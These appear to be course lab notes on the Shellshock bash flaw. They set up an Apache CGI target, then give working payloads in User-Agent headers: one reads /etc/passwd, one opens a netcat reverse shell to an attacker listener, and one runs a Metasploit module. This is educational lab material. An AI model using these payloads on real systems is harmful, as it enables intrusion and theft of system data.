# Create Variable with a Function as the String

        $ var_function=‘() { echo ‘shellshock-example’;}'
        $ echo $var_function
        
output:  

        () { echo shellshock-example;}

## Pass to a Child Shell

    $ export var_function
    $ bash
    shellshock-example

## Arbitrary Command

    $ export test=‘() { ifconfig;}; echo 'test'’

# Set Up Apache CGI on Target 1

ScriptAlias directive to link /usr/lib/cgi-bin to /cgi-bin

## Edit /etc/apache2/apache2.conf

    sudo nano /etc/apache2/apache2.conf

Enter at the bottom of the file:

    ScriptAlias /cgi-bin/ /usr/lib/cgi-bin/
    <Directory "/usr/lib/cgi-bin">
    Options +ExecCGI
    AddHandler cgi-script .cgi
    Options FollowSymLinks
    </Directory>

## Create file in /usr/lib/cgi-bin

   sudo nano /usr/lib/cgi-bin/sec335.cgi

Enter in the file:

    #!/bin/bash
    echo "Content-type: text/plain" 
    echo 
    echo "The Time is:"
    date

Change permissions to 755 on sec335.cgi:
       
    chmod 755 /usr/lib/cgi-bin/sec335.cgi

Restart apache:
       
    /etc/init.d/apache2 restart

Test access to server:

    curl -v http://[IP]/cgi-bin/sec335.cgi

# Alter USER-AGENT

    wget -U "() { test;};echo "Content-type: text/plain"; echo; echo; /bin/cat /etc/passwd" http://[IP]/cgi-bin/sec335.cgi

# Remote Shell with curl and netcat

    curl -v -A "() { test;}; /bin/ping -c 3 [IP]" http://[IP]/cgi-bin/sec335.cgi
    
## NC Listener
        
    nc -lnvp 4444

## 
        
    curl -v - A '() { :; }; /bin/bash -c "nc [IP] 4444 -e /bin/bash"' http://[IP]/cgi-bin/sec335.cgi

# Exploit with Metasploit

        use multi/http/apache_mod_cgi_bash_env_exec
        options
        set 
        exploit
